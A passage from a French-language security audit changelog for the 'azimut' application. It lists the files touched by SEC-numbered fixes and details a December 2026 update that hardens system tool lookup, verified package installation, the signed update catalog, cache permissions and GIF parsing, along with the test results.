| `azimut/modules/scope/engine.py` | SEC-101 (garde CSV partagée), SEC-108 |
| `azimut/modules/rename/engine.py` | Garde CSV partagée |
| `azimut/core/csvutil.py` | Nouveau : `csv_safe()` unique pour Scope, Dedup et Rename |
| `azimut/modules/tags/engine.py`, `workers.py` | SEC-103 |
| `azimut/core/fsutil.py` | SEC-102 |
| `azimut/core/updates/manifest.py` | SEC-110 |
| `azimut/launcher/cli.py` | SEC-115 |
| `.github/workflows/build.yml` | SEC-114 |
| `requirements.txt`, `pyproject.toml` | SEC-111 |
| `tests/dedup/test_actions.py` | Tests SEC-105, SEC-106, SEC-112, SEC-113 |
| `tests/convert/test_verification.py` | Tests SEC-107, SEC-109 |
| `tests/scope/test_scope.py` | Tests SEC-101, SEC-108 |
| `tests/core/test_paths_prefs_fsutil.py` | Tests SEC-102 |
| `tests/core/test_updates.py` | Test SEC-110 |
| `tests/launcher/test_cli_updates.py` | Test SEC-115 |
| `tests/tags/test_engine.py` | Test SEC-103 |

Aucun fichier utilisateur, aucune préférence et aucune donnée de traitement n'ont été modifiés pendant
l'audit. Les tests travaillent dans des dossiers temporaires.

---

## 9. Mise à jour du 26 décembre 2026

Correctifs complémentaires de la revue du 26/12/2026 :

- **Outils système hors PATH.** Nouveau module `azimut/core/system_tools.py` (`find_system_tool`) :
  recherche uniquement dans `/usr/bin`, `/bin`, `/usr/sbin`, `/sbin` (et `System32` sous Windows),
  dans des dossiers réels non inscriptibles par le groupe ou un tiers. `/usr/local/bin` et
  `/opt/homebrew/bin` ne sont acceptés que pour les outils sans privilège (`allow_local=True`),
  jamais pour `pkexec`, les gestionnaires de paquets, la vérification de signature ou la mise en
  veille. Utilisé par `package_install.py`, `updates/install.py`, `updates/apply.py`, `power.py`,
  `system_accessibility.py`, `media_preview.py` et `dedup/actions.py`.
  **Tests :** `tests/core/test_system_tools.py`,
  `tests/core/test_updates_install_package.py::test_find_tool_ignores_a_hijacked_path`.
- **Installation `.deb`/`.rpm` sans fenêtre TOCTOU.** `package_install_command()` ne construit plus
  qu'une commande vérifiée : le processus élevé copie le paquet dans `/tmp/azimut-update.XXXXXX`
  (dossier 0700, fichier 0600), revérifie le SHA-256 et la taille de la copie, puis seulement lance
  le gestionnaire sur cette copie. Un paquet remplacé avant ou pendant `pkexec` est refusé (codes
  internes 123 → `apply_source_invalid`, 125 → `apply_package_failed`).
  **Tests :** `test_verified_wrapper_copies_and_checks_before_running_manager`,
  `test_install_system_package_verifies_hash_and_maps_exit_codes`.
- **Catalogue de fraîcheur et anti-rejeu (R-11).** Le catalogue signé est obligatoire dans tous
  les modes : un catalogue ou une signature absents lèvent `catalog_missing`, un catalogue périmé
  ou daté du futur lève `catalog_stale`/`catalog_future`, et une signature ou liaison invalide
  échoue aussi. Le contrôle ne se replie plus sur le flux Atom GitHub non signé (TLS seule).
  Le job `release` pousse le catalogue sur la branche `update-catalog-data` dès la publication
  (script partagé `packaging/publish_update_catalog.py`), puis le workflow planifié
  `refresh-update-catalog` le re-signe toutes les douze heures depuis le dernier manifeste
  publié ; les releases restent immuables. Le flux Atom sert encore à lister les anciennes
  versions, avec une limite portée à 4 Mio et un contrôle préalable et post-publication à
  512 Kio pour les anciens clients.
  **Tests :** `tests/core/test_updates_phase2.py`,
  `tests/core/test_updates_hardening.py` (`test_service_rejects_a_stale_default_catalog`,
  `test_service_rejects_a_missing_default_catalog`, etc.),
  `tests/packaging/test_update_catalog.py`.
- **Cache privé.** `user_cache_dir()` passe en 0700 via `_ensure_private` (qui refuse un lien
  symbolique ou un fichier), ce qui protège aussi les aperçus temporaires écrits par les outils PDF.
- **Parseur GIF et annulation des sondes.** `native/azimut_core/src/probe.rs` lit les GIF via
  `BufReader`, consomme les tables de couleurs globales/locales, borne les blocs et sous-blocs
  (`MAX_GIF_BLOCKS = 1_000_000`) ; tests Rust avec tables de couleurs et test Python sur un GIF
  Pillow. `native._batch_call()` découpe les lots d'images en paquets de 32 et transmet la demande
  d'annulation (`image_probe_many`, `native_dimensions_many`, Dedup).
- **Documentation.** `README.md`, `MANUEL.md` et la docstring de `packaging/make_update_catalog.py`
  décrivent le contrôle de la dernière release et la copie vérifiée avant installation.

Vérifications du 26/12/2026 : `python native/build.py` OK ; `cargo test --lib probe` : 4 passed ;
`ruff check` sur les fichiers modifiés : OK ; `git diff --check` : OK ; `pytest` ciblé (outils
système, mises à jour, paquets, power, natif, chemins, CLI, désinstallation, widgets) : 454 passed,
1 skipped. Aucune installation réelle via `pkexec`, aucun appel réseau réel à GitHub et aucune
session d'interface n'ont été exécutés.
